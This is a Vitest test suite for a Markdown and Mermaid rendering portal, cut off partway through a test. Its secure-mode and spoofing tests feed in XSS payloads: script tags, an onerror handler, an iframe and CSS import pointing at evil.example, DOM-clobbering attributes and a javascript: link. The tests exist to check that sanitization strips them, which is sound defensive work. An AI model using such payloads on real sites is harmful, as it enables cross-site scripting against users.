import * as React from "react";
import { afterAll, afterEach, beforeAll, describe, expect, test, vi } from "vitest";
import { execFileSync } from "node:child_process";
import { existsSync, readdirSync, readFileSync, statSync } from "node:fs";
import path from "node:path";
import { DocumentMermaidBlock } from "@/components/ui/DocumentMermaidBlock";
import { MarkdownRenderer } from "@/components/ui/MarkdownRenderer";
import { MermaidDiagram } from "@/components/ui/MermaidDiagram";
import { SpecReader, type SpecReaderItem } from "@/components/ui/SpecReader";
import { renderMarkdown, extractMarkdownOutline } from "@/lib/markdown";
import {
  buildMermaidConfig,
  getConfiguredMermaid,
  loadMermaid,
  renderMermaidSvg,
} from "@/lib/mermaid";
import { EntityLabelProvider, buildEntityLabelIndex } from "@/lib/presentation";
import { isSpecDocumentPath, looksLikeSpecId, resolveSpecTarget } from "@/lib/specNav";
import {
  flushUi,
  installMermaidJsdomPolyfills,
  mountElement,
  parseRenderedSvg,
  unmountAllMounted,
  waitUi,
} from "./helpers";

// Build-time only (Vitest + jsdom). The shipped portal bundle needs no Node.js (INV-PORTAL-ZERO-NODE-DEP).

const REPO_ROOT = path.resolve(import.meta.dirname, "../../../../..");
const EIDOS_DIR = path.join(REPO_ROOT, "eidos");

function walkMarkdown(dir: string, out: string[] = []): string[] {
  for (const entry of readdirSync(dir)) {
    if (entry.startsWith(".")) continue;
    const full = path.join(dir, entry);
    if (statSync(full).isDirectory()) walkMarkdown(full, out);
    else if (entry.endsWith(".md")) out.push(full);
  }
  return out;
}

/** Strip YAML frontmatter the same way the portal generator hands bodies to the reader. */
function bodyOf(source: string): string {
  const match = source.match(/^(?:\uFEFF)?---[ \t]*\r?\n[\s\S]*?\r?\n---[ \t]*(?:\r?\n|$)/);
  return match ? source.slice(match[0].length) : source;
}

describe("INV-PORTAL-READING-ERGONOMICS: markdown-it reader", () => {
  test("INV-PORTAL-READING-ERGONOMICS: blockquote with attribution renders cleanly", async () => {
    const { html } = await renderMarkdown(
      ["# Doc", "", "## Manifesto", "", "> Specs are living **code**.", ">", "> — *Demo Manifesto*", ""].join("\n"),
    );
    expect(html).toContain("<blockquote>");
    expect(html).toMatch(/Specs are living <strong>code<\/strong>\./);
    expect(html).toContain("Demo Manifesto");
  });

  test("GFM strikethrough and fenced code blocks with copy bars render", async () => {
    const { html } = await renderMarkdown(
      ["Deprecated ~~legacy~~ API.", "", "```python", "x = 1", "y = 2", "```", ""].join("\n"),
    );
    expect(html).toContain("<s>legacy</s>");
    expect(html).toContain("md-code-block");
    expect(html).toContain("md-copy-btn");
    expect(html).toContain("python");
  });

  test("GFM pipe tables wrap in horizontally scrollable containers", async () => {
    const { html } = await renderMarkdown(
      [
        "| Name | Responsibility |",
        "| :--- | :--- |",
        "| `CMP-A` | Handles **ingestion** |",
        "| `CMP-B` | One-liner |",
        "",
      ].join("\n"),
    );
    expect(html).toContain("md-table-scroll");
    expect(html).toContain("<th");
    expect(html).toContain("Name");
    expect(html).toContain("<code>CMP-B</code>");
    expect(html.match(/<tr>/g)?.length).toBe(3);
  });

  test("canonical top-level GitHub/GitLab 5 alerts render as .md-alert cards while nested alerts stay plain blockquotes", async () => {
    const { html } = await renderMarkdown(
      [
        "> [!NOTE]",
        "> Top-level **note** body.",
        "",
        "> [!WARNING]",
        "> Care needed.",
        "",
        "> Outer quote",
        "> > [!TIP]",
        "> > Nested tip stays a blockquote.",
        "",
      ].join("\n"),
    );
    expect(html).toContain("md-alert md-alert-note");
    expect(html).toContain("Top-level <strong>note</strong> body.");
    expect(html).toContain("md-alert md-alert-warning");
    expect(html).not.toContain("md-alert-tip");
    expect(html).toContain("Nested tip stays a blockquote.");
  });

  test("pure HTML comments outside code are stripped while code comments are preserved", async () => {
    const { html } = await renderMarkdown(
      [
        "Visible before.",
        "",
        "<!-- hidden comment -->",
        "",
        "Inline `<!-- kept in code -->` here.",
        "",
        "```html",
        "<!-- kept in fence -->",
        "```",
        "",
        "    <!-- kept in 4-space indented code block -->",
        "    const x = 1;",
        "",
        "- List item example:",
        "",
        "    ```html",
        "    <!-- kept in 4-space list-nested fence -->",
        "    <div>ok</div>",
        "    ```",
        "",
        "- Nested list:",
        "  - Inner:",
        "",
        "      ```html",
        "      <!-- kept in 6-space nested fence -->",
        "      ```",
        "",
        "Paragraph with <!-- hidden inline comment --> visible text.",
        "",
      ].join("\n"),
    );
    expect(html).toContain("Visible before.");
    expect(html).not.toContain("hidden comment");
    expect(html).not.toContain("hidden inline comment");
    expect(html).toContain("&lt;!-- kept in code --&gt;");
    expect(html).toContain("&lt;!-- kept in fence --&gt;");
    expect(html).toContain("&lt;!-- kept in 4-space indented code block --&gt;");
    expect(html).toContain("&lt;!-- kept in 4-space list-nested fence --&gt;");
    expect(html).toContain("&lt;!-- kept in 6-space nested fence --&gt;");
    expect(html).toContain("visible text.");
  });

  test("relative .md links and #SPEC-ID links map to in-portal spec navigation", async () => {
    const { html } = await renderMarkdown(
      [
        "## Links",
        "",
        "See [the core](#CNT-DEMO-CORE), [CAP-DEMO-PORTAL](#CAP-DEMO-PORTAL), [Persona](../personas/product-lead.md), ",
        "[Core container](containers/core.md), [in-page](#links), [ProtoRel](//cdn.example.com/doc) and [Example](https://example.com).",
        "",
      ].join("\n"),
    );
    const tpl = document.createElement("template");
    tpl.innerHTML = html;
    const refs = [...tpl.content.querySelectorAll("a[data-spec-ref]")].map((a) => a.getAttribute("data-spec-ref"));
    expect(refs).toEqual(["CNT-DEMO-CORE", "CAP-DEMO-PORTAL", "../personas/product-lead.md", "containers/core.md"]);
    for (const a of tpl.content.querySelectorAll("a[data-spec-ref]")) {
      expect(a.getAttribute("href")).toMatch(/^#spec\//);
      expect(a.hasAttribute("target")).toBe(false);
    }
    // In-page anchor resolves to `spec-` prefixed heading id; external & protocol-relative links open safely.
    expect(tpl.content.querySelector('a[href="#spec-links"]')?.hasAttribute("data-spec-ref")).toBe(false);
    const ext = tpl.content.querySelector('a[href="https://example.com"]');
    expect(ext?.getAttribute("target")).toBe("_blank");
    expect(ext?.getAttribute("rel")).toBe("noopener noreferrer");
    const protoRel = tpl.content.querySelector('a[href="//cdn.example.com/doc"]');
    expect(protoRel?.getAttribute("target")).toBe("_blank");
    expect(protoRel?.getAttribute("rel")).toBe("noopener noreferrer");
  });

  test("spec targets resolve against the catalog by id and by relative .md path", () => {
    const specs = [
      { id: "CNT-DEMO-CORE", path: "eidos/architecture/containers/core.md" },
      { id: "PER-PRODUCT-LEAD", path: "eidos/personas/product-lead.md" },
      { id: "SYS-DEMO", path: "eidos/system.md" },
    ];
    expect(resolveSpecTarget(specs, "CNT-DEMO-CORE")?.id).toBe("CNT-DEMO-CORE");
    expect(resolveSpecTarget(specs, "#cnt-demo-core")?.id).toBe("CNT-DEMO-CORE");
    expect(resolveSpecTarget(specs, "../personas/product-lead.md")?.id).toBe("PER-PRODUCT-LEAD");
    expect(resolveSpecTarget(specs, "/work/repo/eidos/architecture/containers/core.md")?.id).toBe("CNT-DEMO-CORE");
    expect(resolveSpecTarget(specs, "containers/core.md")?.id).toBe("CNT-DEMO-CORE");
    expect(resolveSpecTarget(specs, "../system.md#vision")?.id).toBe("SYS-DEMO");
    expect(resolveSpecTarget(specs, "nope.md")).toBeUndefined();
    expect(looksLikeSpecId("CAP-DEMO-PORTAL")).toBe(true);
    expect(looksLikeSpecId("section-one")).toBe(true);
    expect(isSpecDocumentPath("https://x.io/a.md")).toBe(false);
  });

  test("secure mode: raw HTML is escaped/neutralized and DOM clobbering is blocked", async () => {
    const { html } = await renderMarkdown(
      [
        "## c4DiagramContainer",
        "",
        '<script>window.__pwned = true</script><img src=x onerror="window.__pwned = true"><iframe src="https://evil.example"></iframe><style>@import url(https://evil.example/x.css)</style><a id="location" name="cookie" href="https://evil.example">clobber</a>',
        "",
        "[click](javascript:alert(1))",
        "",
      ].join("\n"),
    );
    const tpl = document.createElement("template");
    tpl.innerHTML = html;
    expect(tpl.content.querySelectorAll("script, iframe, style, img, a:not(.heading-anchor-link)")).toHaveLength(0);
    expect(tpl.content.querySelector('[id="location"], [name="cookie"], [onerror]')).toBeNull();
    expect(html).not.toContain('id="c4diagramcontainer"');
    expect(html).toContain('id="spec-c4diagramcontainer"');
    expect(html).not.toMatch(/href="javascript:/i);
  });

  test("INV-PORTAL-XSS-AND-SERVER-ISOLATION: Mermaid config enforces strict securityLevel, secure keys, htmlLabels, and hardened dompurifyConfig", () => {
    for (const dark of [true, false]) {
      const cfg = buildMermaidConfig(dark);
      expect(cfg.securityLevel).toBe("strict");
      expect(cfg.htmlLabels).toBe(true);
      expect(Array.isArray(cfg.secure)).toBe(true);
      for (const key of [
        "secure",
        "securityLevel",
        "maxTextSize",
        "maxEdges",
        "themeCSS",
        "fontFamily",
        "theme",
        "themeVariables",
        "htmlLabels",
        "flowchart",
        "dompurifyConfig",
      ]) {
        expect(cfg.secure).toContain(key);
      }
      expect(cfg.dompurifyConfig?.SANITIZE_DOM).toBe(true);
      expect(cfg.dompurifyConfig?.ALLOW_DATA_ATTR).toBe(false);
      for (const tag of [
        "dialog",
        "form",
        "input",
        "button",
        "textarea",
        "select",
        "option",
        "fieldset",
        "img",
        "audio",
        "video",
        "source",
        "track",
        "picture",
        "iframe",
        "object",
        "embed",
        "link",
        "meta",
        "base",
        "script",
        "noscript",
        "template",
        "math",
      ]) {
        expect(cfg.dompurifyConfig?.FORBID_TAGS).toContain(tag);
      }
      for (const attr of ["id", "name", "popover", "src", "poster", "xlink:href", "data-spec-ref"]) {
        expect(cfg.dompurifyConfig?.FORBID_ATTR).toContain(attr);
      }
    }
  });

  test("outline ids equal the rendered heading ids (levels 2 and 3)", async () => {
    const body = ["# Title", "", "## Problem Statement", "", "### Detail A", "", "## Problem Statement", "", "### Title", ""].join("\n");
    const outline = await extractMarkdownOutline(body);
    expect(outline.map((o) => [o.level, o.text])).toEqual([
      [2, "Problem Statement"],
      [3, "Detail A"],
      [2, "Problem Statement"],
      [3, "Title"],
    ]);
    const ids = outline.map((o) => o.id);
    expect(new Set(ids).size).toBe(ids.length);
    const { html } = await renderMarkdown(body);
    for (const id of ids) expect(html).toContain(`id="${id}"`);
    expect(html).toContain("spec-heading");
    expect(html).toContain("heading-anchor-link");
    expect(html).not.toContain('id="toc"');
  });
});

describe("every living specification converts", () => {
  const files = walkMarkdown(EIDOS_DIR);

  test("repository has living specs to convert", () => {
    expect(files.length).toBeGreaterThan(30);
  });

  test("INV-PORTAL-READING-ERGONOMICS & INV-MARKDOWN-DIALECT-ENFORCEMENT: every eidos/**/*.md body renders cleanly with matching outline IDs and zero unconverted AsciiDoc markers", async () => {
    const failures: string[] = [];
    for (const file of files) {
      const rel = path.relative(REPO_ROOT, file);
      try {
        const body = bodyOf(readFileSync(file, "utf8"));
        const { html, outline } = await renderMarkdown(body);
        if (!html.trim()) failures.push(`${rel}: empty output`);
        const tpl = document.createElement("template");
        tpl.innerHTML = html;
        tpl.content.querySelectorAll("pre, code").forEach((n) => n.remove());
        const plainText = tpl.content.textContent || "";
        for (const raw of ["|===", "[quote", "[source,", "xref:", "link:"]) {
          if (plainText.includes(raw)) failures.push(`${rel}: unconverted marker ${JSON.stringify(raw)}`);
        }
        const ids = outline.map((o) => o.id);
        if (new Set(ids).size !== ids.length) failures.push(`${rel}: duplicate heading ids`);
        for (const id of ids) if (!html.includes(`id="${id}"`)) failures.push(`${rel}: outline id ${id} missing in HTML`);
      } catch (err) {
        failures.push(`${rel}: ${(err as Error).message}`);
      }
    }
    expect(failures).toEqual([]);
  });

  test("eidos/system.md manifesto blockquote is rendered", async () => {
    const body = bodyOf(readFileSync(path.join(EIDOS_DIR, "system.md"), "utf8"));
    const { html } = await renderMarkdown(body);
    expect(html).toContain("<blockquote>");
    expect(html).toContain("Eidos Manifesto");
  });
});

// --- Mermaid sources emitted by the portal generator parse with the bundled mermaid -------------

// Directly parse diagram-relevant living specs and invoke Eidos's own Mermaid generators
// without triggering SpecValidator.validate_directory(), ArchitecturalIndex.sync(),
// audit_memories(), or compute_governance_health().
const PY_DUMP = String.raw`
import contextlib, orjson, posixpath, sqlite3, sys
from pathlib import Path
from eidos.core.spec.parser import parse_spec_file
from eidos.core.workspace.project import load_project, normalize_rel_path
from eidos.portal.design_payload import _extract_design_systems
from eidos.portal.explorations import _coerce_portal_str, _resolve_portal_roots
from eidos.portal.generator import _build_portal_architecture_payload, _to_repo_rel_posix
from eidos.portal.mermaid import (
    _generate_c4_component_mermaid,
    _generate_c4_containers_mermaid,
    _generate_c4_context_mermaid,
)

eidos_path, repo_root = _resolve_portal_roots(Path(sys.argv[1]))
project = load_project(repo_root)
needed_types = {
    "product/system",
    "tech/architecture",
    "product/persona",
    "tech/container",
    "tech/component",
    "tech/contract",
    "design/system",
    "design/client",
    "design/screen",
    "design/flow",
    "design/ui-component",
}

specs = []
specs_by_type = {}
path_to_id = {}
for fp in sorted(eidos_path.rglob("*.md")):
    if fp.name.lower() == "readme.md" or fp.name.startswith("_") or fp.is_symlink():
        continue
    rel_parts = fp.relative_to(eidos_path).parts
    if any(part.startswith(".") for part in rel_parts):
        continue
    if rel_parts and rel_parts[0] in ("deltas", "memory", "explorations"):
        continue
    doc = parse_spec_file(fp)
    if doc.doc_type not in needed_types:
        continue
    rel_path = _to_repo_rel_posix(doc.file_path, repo_root)
    doc_fm = doc.frontmatter if isinstance(doc.frontmatter, dict) else {}
    doc_id = _coerce_portal_str(doc.doc_id)
    doc_title = _coerce_portal_str(doc.title, doc_id)
    item = {
        "id": doc_id,
        "title": doc_title,
        "type": doc.doc_type,
        "schema": doc.schema_ref,
        "path": rel_path,
        "filename": doc.file_path.name,
        "frontmatter": doc_fm,
        "body": doc.body,
        "is_valid": doc.is_valid,
        "errors": doc.errors,
    }
    specs.append(item)
    specs_by_type.setdefault(doc.doc_type, []).append(item)
    clean_fp = normalize_rel_path(rel_path).lower()
    if doc_id and clean_fp:
        path_to_id[clean_fp] = doc_id
        path_to_id[clean_fp[6:] if clean_fp.startswith("eidos/") else f"eidos/{clean_fp}"] = doc_id

def resolve_ref_id(raw_val, source_file_path=None):
    val = str(raw_val or "").strip()
    if not val:
        return ""
    raw_slash = val.replace("\\", "/")
    is_explicit_rel = raw_slash.startswith(("./", "../")) or ".." in raw_slash.split("/")
    norm = normalize_rel_path(val).lower()
    if source_file_path and ("/" in norm or norm.endswith(".md")):
        base_dir = posixpath.dirname(normalize_rel_path(str(source_file_path)).lower())
        joined = posixpath.normpath(posixpath.join(base_dir, norm)) if base_dir else posixpath.normpath(norm)
        if joined in path_to_id:
            return path_to_id[joined]
        if is_explicit_rel:
            return val
    if norm in path_to_id:
        return path_to_id[norm]
    rel_tail = norm
    while rel_tail.startswith("../"):
        rel_tail = rel_tail[3:]
    if rel_tail and ("/" in rel_tail or rel_tail.endswith(".md")):
        matched = {cid for cp, cid in path_to_id.items() if cp == rel_tail or cp.endswith(f"/{rel_tail}")}
        if len(matched) == 1:
            return next(iter(matched))
    return val

live_ids = {s["id"] for s in specs if s["id"]}
edge_rows = []
seen_edges = set()

db_path = eidos_path / ".cache" / "index.db"
if db_path.is_file():
    try:
        with contextlib.closing(sqlite3.connect(f"{db_path.resolve().as_uri()}?mode=ro", uri=True, timeout=0.5)) as ro:
            cached_rows = ro.execute(
                "SELECT source_id, target_id, rel_type FROM edges WHERE rel_type IN ('consumes_api', 'depends_on', 'part_of', 'realizes', 'delivered_by', 'has_screen', 'has_flow');"
            ).fetchall()
        for src_id, dst_id, rel_type in cached_rows:
            if src_id in live_ids and dst_id in live_ids:
                key = (src_id, dst_id, rel_type)
                if key not in seen_edges:
                    seen_edges.add(key)
                    edge_rows.append(key)
    except sqlite3.Error:
        pass

ctr_owner = {}
for ct in specs_by_type.get("tech/contract", []):
    cid = _coerce_portal_str(ct.get("id"))
    cnt = resolve_ref_id(_coerce_portal_str(ct["frontmatter"].get("container")), source_file_path=ct.get("path"))
    if cid and cnt:
        ctr_owner[cid] = cnt
for c in specs_by_type.get("tech/container", []):
    cnt_id = _coerce_portal_str(c.get("id"))
    raw_ctrs = c["frontmatter"].get("contracts")
    if isinstance(raw_ctrs, dict):
        raw_prov = raw_ctrs.get("provides")
        prov_list = raw_prov if isinstance(raw_prov, list) else ([raw_prov] if raw_prov else [])
        for prov in prov_list:
            pid = resolve_ref_id(_coerce_portal_str(prov.get("id") if isinstance(prov, dict) else prov), source_file_path=c.get("path"))
            if pid and cnt_id:
                ctr_owner.setdefault(pid, cnt_id)
for c in specs_by_type.get("tech/container", []):
    src_cnt = _coerce_portal_str(c.get("id"))
    raw_ctrs = c["frontmatter"].get("contracts")
    if isinstance(raw_ctrs, dict):
        raw_cons = raw_ctrs.get("consumes")
        cons_list = raw_cons if isinstance(raw_cons, list) else ([raw_cons] if raw_cons else [])
        for cons in cons_list:
            cid = resolve_ref_id(_coerce_portal_str(cons.get("id") if isinstance(cons, dict) else cons), source_file_path=c.get("path"))
            dst_cnt = ctr_owner.get(cid)
            if src_cnt and dst_cnt and src_cnt != dst_cnt:
                key = (src_cnt, dst_cnt, "depends_on")
                if key not in seen_edges:
                    seen_edges.add(key)
                    edge_rows.append(key)

with contextlib.closing(sqlite3.connect(":memory:")) as conn:
    conn.row_factory = sqlite3.Row
    conn.execute("CREATE TABLE edges (source_id TEXT, target_id TEXT, rel_type TEXT);")
    if edge_rows:
        conn.executemany("INSERT INTO edges (source_id, target_id, rel_type) VALUES (?, ?, ?);", edge_rows)

    contracts, components, _ = _build_portal_architecture_payload(specs_by_type, conn, resolve_ref_id)
    personas = []
    for s in specs_by_type.get("product/persona", []):
        p = dict(s["frontmatter"])
        p["id"] = _coerce_portal_str(p.get("id")) or _coerce_portal_str(s.get("id"))
        p["title"] = _coerce_portal_str(p.get("title")) or _coerce_portal_str(s.get("title")) or p["id"] or "Persona"
        raw_role = _coerce_portal_str(p.get("role_type")).strip()
        p["role"] = raw_role.replace("_", " ").title() if raw_role else "Actor Persona"
        p["archetype"] = raw_role if raw_role else "persona"
        personas.append(p)

    arch_doc = next((s for s in specs if s["type"] == "tech/architecture"), None)
    sys_doc = next((s for s in specs if s["type"] == "product/system"), None)
    system_title = (
        _coerce_portal_str(sys_doc["frontmatter"].get("title") if sys_doc else None)
        or _coerce_portal_str(arch_doc["frontmatter"].get("title") if arch_doc else None)
        or _coerce_portal_str(getattr(project, "system_title", None))
        or "Living Architecture System"
    )
    system_id = (
        _coerce_portal_str(sys_doc["id"] if sys_doc else None)
        or _coerce_portal_str(getattr(project, "system_id", None))
        or "SYS-001"
    )
    raw_arch_fm = arch_doc.get("frontmatter") if arch_doc else None
    arch_fm = raw_arch_fm if isinstance(raw_arch_fm, dict) else {}
    c4_ctx_raw = arch_fm.get("c4_context")
    c4_ctx_dict = c4_ctx_raw if isinstance(c4_ctx_raw, dict) else {}
    ext_raw = c4_ctx_dict.get("external_systems")
    ext_systems = ext_raw if isinstance(ext_raw, list) else []

    design_data = _extract_design_systems(eidos_path, specs_by_type, resolve_ref_id, conn=conn, repo_root=repo_root)

out = {
    "c4_context": _generate_c4_context_mermaid(personas, system_id, system_title, external_systems=ext_systems),
    "c4_containers": _generate_c4_containers_mermaid(
        components,
        system_id=system_id,
        system_title=system_title,
        contracts=contracts,
        personas=personas,
    ),
}
for comp in components:
    out["c4_components:" + comp["id"]] = _generate_c4_component_mermaid(comp, components, contracts=contracts)
for s in design_data.get("screens", []):
    if s.get("mermaid"):
        out["screen:" + s["id"]] = s["mermaid"]
for f in design_data.get("flows", []):
    if f.get("mermaid"):
        out["flow:" + f["id"]] = f["mermaid"]
print(orjson.dumps(out).decode("utf-8"))
`;

function loadMermaidSources(): Record<string, string> | null {
  const candidates = [
    process.env.EIDOS_PYTHON,
    path.join(REPO_ROOT, ".venv/bin/python"),
    path.join(REPO_ROOT, ".venv/Scripts/python.exe"),
    "python3",
    "python",
  ].filter(
    (c): c is string => Boolean(c) && (c === "python3" || c === "python" || existsSync(c as string)),
  );
  for (const py of candidates) {
    try {
      const raw = execFileSync(py, ["-c", PY_DUMP, EIDOS_DIR], { encoding: "utf8", maxBuffer: 64 * 1024 * 1024 });
      return JSON.parse(raw.trim().split("\n").pop() as string);
    } catch {
      // try next interpreter
    }
  }
  return null;
}

describe("Mermaid sources from generator.py parse with the bundled mermaid", () => {
  let sources: Record<string, string> | null = null;
  beforeAll(() => {
    sources = loadMermaidSources();
  });

  test("python interpreter with eidos installed is available (set EIDOS_PYTHON otherwise)", () => {
    expect(sources, "no python interpreter could import eidos.portal.generator").not.toBeNull();
  });

  test("INV-PORTAL-INTERACTIVE-C4: every C4 / screen / flow diagram passes mermaid.parse()", async () => {
    expect(sources).not.toBeNull();
    const mermaid = (await import("mermaid")).default;
    mermaid.initialize({ startOnLoad: false, securityLevel: "strict" });
    const entries = Object.entries(sources!);
    expect(entries.length).toBeGreaterThanOrEqual(8);
    const failures: string[] = [];
    for (const [name, src] of entries) {
      try {
        const result = await mermaid.parse(src);
        if (!result) failures.push(`${name}: parse returned falsy`);
      } catch (err) {
        failures.push(`${name}: ${(err as Error).message}`);
      }
    }
    expect(failures).toEqual([]);
  });
});

describe("INV-PORTAL-DOCUMENT-MERMAID-RENDERING: token Mermaid extraction, serialized queue & portal mounting", () => {
  afterEach(async () => {
    vi.restoreAllMocks();
    await unmountAllMounted();
    document.documentElement.classList.remove("dark");
  });

  test("extracts fenced ```mermaid and ~~~mermaid blocks across nesting, case variants, and verbatim chars while ignoring comments and outer code examples", async () => {
    const body = [
      "# Embedded Diagram Showcase",
      "",
      "```mermaid",
      "flowchart LR",
      '  A["Line 1<br/>Line 2"] --> B["<<interface>>"]',
      "```",
      "",
      "~~~mermaid",
      "graph TD",
      "  LitA --> LitB",
      "~~~",
      "",
      "```MERMAID",
      "sequenceDiagram",
      "  Alice->>Bob: Hi & Bye",
      "```",
      "",
      "- List item",
      "",
      "  ```mermaid",
      "  graph TD",
      "    List1 --> List2",
      "  ```",
      "",
      "> [!NOTE]",
      "> ```mermaid",
      "> graph TD",
      ">   Note1 --> Note2",
      "> ```",
      "",
      "<!--",
      "```mermaid",
      "graph TD",
      "  CommentedOut --> Ignored",
      "```",
      "-->",
      "",
      "````markdown",
      "```mermaid",
      "graph TD",
      "  ExampleDoc --> Ignored",
      "```",
      "````",
      "",
      "```python",
      "print('regular code block')",
      "```",
      "",
    ].join("\n");

    const first = await renderMarkdown(body);
    const second = await renderMarkdown(body);

    // Deterministic output HTML across parses despite per-parse CSPRNG nonces
    expect(first.html).toBe(second.html);
    expect(first.mermaidBlocks).toHaveLength(5);

    expect(first.mermaidBlocks[0].code).toBe('flowchart LR\n  A["Line 1<br/>Line 2"] --> B["<<interface>>"]');
    expect(first.mermaidBlocks[1].code).toContain("LitA --> LitB");
    expect(first.mermaidBlocks[2].code).toBe("sequenceDiagram\n  Alice->>Bob: Hi & Bye");
    expect(first.mermaidBlocks[3].code).toContain("List1 --> List2");
    expect(first.mermaidBlocks[4].code).toContain("Note1 --> Note2");

    // Comments and outer markdown examples must never be extracted
    const joinedCodes = first.mermaidBlocks.map((b) => b.code).join("\n");
    expect(joinedCodes).not.toContain("CommentedOut");
    expect(joinedCodes).not.toContain("ExampleDoc");

    // Slots are placed cleanly and non-Mermaid source blocks retain copy bars
    const tpl = document.createElement("template");
    tpl.innerHTML = first.html;
    const slots = [...tpl.content.querySelectorAll(".md-mermaid-slot[data-mermaid-index]")];
    expect(slots.map((el) => el.getAttribute("data-mermaid-index"))).toEqual(["0", "1", "2", "3", "4"]);
    expect(tpl.content.querySelectorAll(".md-copy-btn")).toHaveLength(2);
    expect(first.html).not.toMatch(/md-mermaid-m[a-f0-9]+-/);
  });

  test("unconditionally strips raw-HTML slot spoofing with and without real Mermaid blocks", async () => {
    const spoofWithoutMermaid = [
      "# Spoof Only",
      "",
      '<div class="md-mermaid-slot md-mermaid-mdeadbeef-0" data-mermaid-index="0">spoofed</div>',
      '<svg><script>alert(1)</script></svg><style>body{display:none}</style>',
      "",
    ].join("\n");

    const resNoMermaid = await renderMarkdown(spoofWithoutMermaid);
    expect(resNoMermaid.mermaidBlocks).toEqual([]);
    const tplNo = document.createElement("template");
    tplNo.innerHTML = resNoMermaid.html;
    expect(tplNo.content.querySelectorAll(".md-mermaid-slot")).toHaveLength(0);
    expect(tplNo.content.querySelectorAll("[data-mermaid-index]")).toHaveLength(0);
    expect(tplNo.content.querySelectorAll("svg, style, script")).toHaveLength(0);

    const spoofWithRealMermaid = [
      "# Spoof Plus Real",
      "",
      '<div class="md-mermaid-slot md-mermaid-mfake-0" data-mermaid-index="0">spoofed</div>',
      "",
      "```mermaid",
      "flowchart LR",
      "  RealA --> RealB",
      "```",
      "",
    ].join("\n");

    const resWithReal = await renderMarkdown(spoofWithRealMermaid);
    expect(resWithReal.mermaidBlocks).toHaveLength(1);
    const tpl = document.createElement("template");
    tpl.innerHTML = resWithReal.html;
    const slots = tpl.content.querySelectorAll(".md-mermaid-slot");
    expect(slots).toHaveLength(1);
    expect(slots[0].getAttribute("data-mermaid-index")).toBe("0");
    expect(slots[0].textContent).toBe("");
  });

  test("extracts embedded Mermaid blocks from real living .md specs and validates via mermaid.parse()", async () => {
    const specPaths = [
      "eidos/architecture/system-architecture.md",
      "eidos/design/flows/cli-serve-and-browse.md",
      "eidos/design/clients/web-portal/flows/spec-exploration.md",
    ];
    const mermaid = await loadMermaid();
    mermaid.initialize({ startOnLoad: false, securityLevel: "strict" });

    for (const rel of specPaths) {
      const body = bodyOf(readFileSync(path.join(REPO_ROOT, rel), "utf8"));
      const rendered = await renderMarkdown(body);
      expect(rendered.mermaidBlocks.length, `${rel} should expose embedded Mermaid blocks`).toBeGreaterThanOrEqual(1);
      expect(rendered.html).toContain('class="md-mermaid-slot"');

      for (const block of rendered.mermaidBlocks) {
        const parsed = await mermaid.parse(block.code);
        expect(parsed, `${rel} block #${block.index} must pass mermaid.parse()`).toBeTruthy();
      }
    }
  });

  test("renderMermaidSvg serializes concurrent renders, tracks theme switches, rejects empty input, and removes orphan #d<id> error nodes", async () => {
    await expect(renderMermaidSvg("empty", "   ", true)).rejects.toThrow(/Empty Mermaid/);

    const mermaid = await loadMermaid();
    const initSpy = vi.spyOn(mermaid, "initialize").mockImplementation(() => undefined);
    let inFlight = 0;
    let maxConcurrent = 0;
    const observedIds: string[] = [];

    vi.spyOn(mermaid, "render").mockImplementation(async (uid: string, src: string) => {
      inFlight += 1;
      maxConcurrent = Math.max(maxConcurrent, inFlight);
      observedIds.push(uid);
      await new Promise((r) => setTimeout(r, 10));
      if (src.includes("FAIL_NODE")) {
        const orphan = document.createElement("div");
        orphan.id = `d${uid}`;
        document.body.appendChild(orphan);
        inFlight -= 1;
        throw new Error("boom");
      }
      inFlight -= 1;
      return { svg: `<svg id="${uid}" viewBox="0 0 300 150"></svg>`, diagramType: "flowchart" };
    });

    await getConfiguredMermaid(false);
    initSpy.mockClear();

    const [r1, r2, r3] = await Promise.allSettled([
      renderMermaidSvg("doc 0", "flowchart LR\n  A --> B", false),
      renderMermaidSvg("doc 1", "flowchart LR\n  FAIL_NODE", false),
      renderMermaidSvg("doc 2", "flowchart LR\n  C --> D", true),
    ]);

    expect(maxConcurrent).toBe(1);
    expect(r1.status).toBe("fulfilled");
    expect(r2.status).toBe("rejected");
    expect(r3.status).toBe("fulfilled");
    expect(initSpy).toHaveBeenCalledTimes(1);
    expect(initSpy).toHaveBeenCalledWith(expect.objectContaining({ securityLevel: "strict", theme: "dark" }));
    expect(new Set(observedIds).size).toBe(3);
    for (const uid of observedIds) {
      expect(uid).toMatch(/^eidos-mermaid-doc-\d+-\d+$/);
      expect(document.getElementById(`d${uid}`)).toBeNull();
    }
  });

  test("MarkdownRenderer mounts sibling DocumentMermaidBlock portals with modifier-wheel zoom, View Source/Copy, dark-mode reactivity, spec switching, and error-to-valid recovery", async () => {
    const mermaid = await loadMermaid();
    const renderedThemes: string[] = [];
    vi.spyOn(mermaid, "initialize").mockImplementation((cfg) => {
      renderedThemes.push(String(cfg?.theme || ""));
    });
    vi.spyOn(mermaid, "render").mockImplementation(async (uid: string, src: string) => {
      if (src.includes("MALFORMED")) {
        throw new Error("Syntax error: unexpected token CMP-LEAK-999");
      }
      return {
        svg: `<svg id="${uid}" viewBox="0, 0, 400, 200"><text>${src.includes("SecondSpec") ? "SecondSpec" : "FirstSpec"}</text></svg>`,
        diagramType: "flowchart",
      };
    });

    const clipboardWrite = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText: clipboardWrite },
      configurable: true,
    });

    const onNavigateSpec = vi.fn();

    const validDoc = [
      "# Spec One",
      "",
      "See [Portal](#CNT-DEMO-PORTAL).",
      "",
      "```mermaid",
      "flowchart LR",
      "  FirstSpec --> End",
      "```",
      "",
      "```python",
      "x = 42",
      "```",
      "",
    ].join("\n");

    const { container: mountedContainer, rerender } = await mountElement(
      React.createElement(MarkdownRenderer, {
        content: validDoc,
        specId: "SPEC-A",
        onNavigateSpec,
      }),
    );
    await waitUi(40);

    const slot = mountedContainer.querySelector(".md-mermaid-slot[data-mermaid-index='0']");
    expect(slot).not.toBeNull();
    const figure = slot!.querySelector<HTMLElement>('[data-document-mermaid="true"]');
    expect(figure).not.toBeNull();
    expect(figure!.getAttribute("role")).toBe("figure");
    const renderedSvg = figure!.querySelector<SVGSVGElement>("svg[id^='eidos-mermaid-']");
    expect(renderedSvg).not.toBeNull();
    expect(figure!.textContent).toContain("100%");
    expect(figure!.innerHTML).not.toContain("scale(-");

    // Modifier-wheel zoom
    const canvas = renderedSvg!.closest<HTMLElement>("[style*='min-height']")!;
    expect(canvas).not.toBeNull();
    const plainWheel = new WheelEvent("wheel", { deltaY: -100, bubbles: true, cancelable: true });
    await React.act(async () => {
